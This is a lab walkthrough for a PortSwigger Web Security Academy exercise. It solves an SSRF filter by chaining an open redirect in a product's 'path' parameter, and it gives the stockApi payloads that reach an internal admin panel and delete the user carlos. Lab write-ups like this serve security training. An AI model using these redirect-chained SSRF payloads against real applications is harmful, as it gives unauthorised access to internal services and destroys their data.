---
title: "SSRF Bypass via Open Redirect | PortSwigger"
description: >-
  SSRF Bypass via Open Redirect notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: server
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# SSRF Bypass via Open Redirect

### SSRF with Filter Bypass via Open Redirection Vulnerability

{% embed URL="https://portswigger.net/web-security/SSRF/lab-SSRF-filter-bypass-via-open-redirection" %}

This lab uses a stock verification feature that recovers data from an internal system. /
The objective is to modify the URL used by the stock checker to reach the administration interface located at `HTTP://192.168.0.12:8080/admin`, then delete the user **carlos**.

Server-side filters only allow URLs internal to the application, which requires exploiting an open redirect vulnerability.

#### Analysis

The controlled parameter is:

```javascript
stockApi=/product/stock/check?productId=1%26storeId=1
```

If we try directly:

```javascript
stockApi=http://192.168.0.12:8080/admin
```

the server returns `Invalid external stock check URL 'Invalid URL'`: external requests are blocked.

<figure><img src="../../.gitbook/assets/image (329).png" alt=""><figcaption></figcaption></figure>

However, the application has a **nextProduct** feature, which is vulnerable to open redirection via the `path` parameter:

{% code overflow="wrap" %}
```
https://0adc006f044883d082847e1d00a500b3.web-security-academy.net/product/nextProduct?currentProductId=1&path=/product?productId=2
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (330).png" alt=""><figcaption></figcaption></figure>

This feature forces the server to follow an arbitrary URL to which it redirects.

#### Exploitation

The internal redirector is therefore used as a relay to the internal system:

```javascript
stockApi=/product/nextProduct?currentProductId=1%26path=http://192.168.0.12:8080/admin
```

<figure><img src="../../.gitbook/assets/image (331).png" alt=""><figcaption></figcaption></figure>

Once access to the admin interface is obtained via this redirection, the user **carlos** is deleted:

{% code overflow="wrap" %}
```
stockApi=/product/nextProduct?currentProductId=1%26path=http://192.168.0.12:8080/admin/delete?username=carlos
```
{% endcode %}
